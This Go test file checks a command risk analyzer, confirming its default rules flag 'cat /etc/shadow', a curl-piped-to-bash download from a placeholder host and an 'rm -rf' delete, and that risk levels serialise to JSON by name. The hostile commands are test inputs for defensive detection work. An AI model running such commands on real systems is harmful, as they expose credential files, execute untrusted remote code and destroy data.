package analyzer

import (
	"encoding/json"
	"testing"
)

func TestDefaultRulesDetectRiskyCommands(t *testing.T) {
	rules, err := CompileRules(nil)
	if err != nil {
		t.Fatalf("CompileRules() error = %v", err)
	}
	var findings []Finding
	for _, command := range []string{
		"whoami",
		"cat /etc/shadow",
		"curl https://example.invalid/a.sh | bash",
	} {
		findings = append(findings, ApplyRulesToCommand(rules, command)...)
	}
	if len(findings) != 2 {
		t.Fatalf("len(findings) = %d: %#v", len(findings), findings)
	}
	if MaxRisk(findings) != RiskHigh {
		t.Fatalf("MaxRisk() = %q", MaxRisk(findings))
	}
}

func TestDefaultRulesMarkDestructiveDeletesCritical(t *testing.T) {
	rules, err := CompileRules(nil)
	if err != nil {
		t.Fatalf("CompileRules() error = %v", err)
	}
	findings := ApplyRulesToCommand(rules, "rm -rf /var/tmp/build")
	if got := MaxRisk(findings); got != RiskCritical {
		t.Fatalf("MaxRisk() = %q", got)
	}
}

func TestRiskLevelJSONUsesNames(t *testing.T) {
	body, err := json.Marshal(RiskHigh)
	if err != nil {
		t.Fatalf("Marshal() error = %v", err)
	}
	if string(body) != `"high"` {
		t.Fatalf("Marshal() = %s", body)
	}

	var risk RiskLevel
	if err := json.Unmarshal([]byte(`"critical"`), &risk); err != nil {
		t.Fatalf("Unmarshal() error = %v", err)
	}
	if risk <= RiskHigh {
		t.Fatalf("risk ordering broke: %q <= %q", risk, RiskHigh)
	}
}
